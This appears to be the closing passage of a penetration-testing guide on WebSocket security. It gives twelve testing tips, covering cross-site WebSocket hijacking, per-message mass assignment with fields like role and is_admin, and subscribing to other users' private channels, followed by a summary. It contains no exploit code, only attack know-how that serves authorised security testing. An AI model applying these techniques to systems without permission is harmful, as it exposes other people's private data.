1. CSWSH is easy to miss: always test from a different origin, and use a sandboxed iframe for `null`.
2. WS auth often relies on a pre-auth message. Enumerate what the server accepts before auth.
3. Binary versus text frame confusion crashes handlers and skips text filters; also test advertised
   length against actual length for memory disclosure.
4. Enumerate message types from the bundle: the JS finds them all; grep for socket emit calls and
   subscription names.
5. Per-message mass assignment is like HTTP mass assignment but almost never tested: add `role`,
   `is_admin`, `user_id`, `tenant_id`.
6. Long-lived connection plus token rotation gap: revoke a token and check whether the socket survives.
7. Subscribing to another user's private channel is instant critical; try `user:{other_id}`, `admin`,
   `debug`, `internal`, and wildcards.
8. WS rate limits are usually missing: replay an action over the socket when HTTP limits it.
9. Mobile apps love sockets: intercept with a proxy plus Frida; mobile socket auth is often weaker.
10. For SSE, the CSWSH principle applies and `EventSource` sends cookies cross-origin by default; the
    procedure is in `sse`.
11. Dual-path sanitization: always compare the REST GET with the WS broadcast for the same object; a
    mismatch means one path skips validation.
12. GraphQL subscriptions: introspect the subscription type and try each field as a low-privilege user;
    per-subscription auth is frequently absent.

## Summary

WebSocket security is two questions on one connection: who does the socket think you are, and what does
it let you do. The handshake is an HTTP request with no same-origin policy behind it, so the Origin
matrix decides cross-site exposure; the frames are an API with a home-made schema, so the channel and
message tests find the authorization gaps. The proof is the handshake plus a frame pair showing another
principal's data.
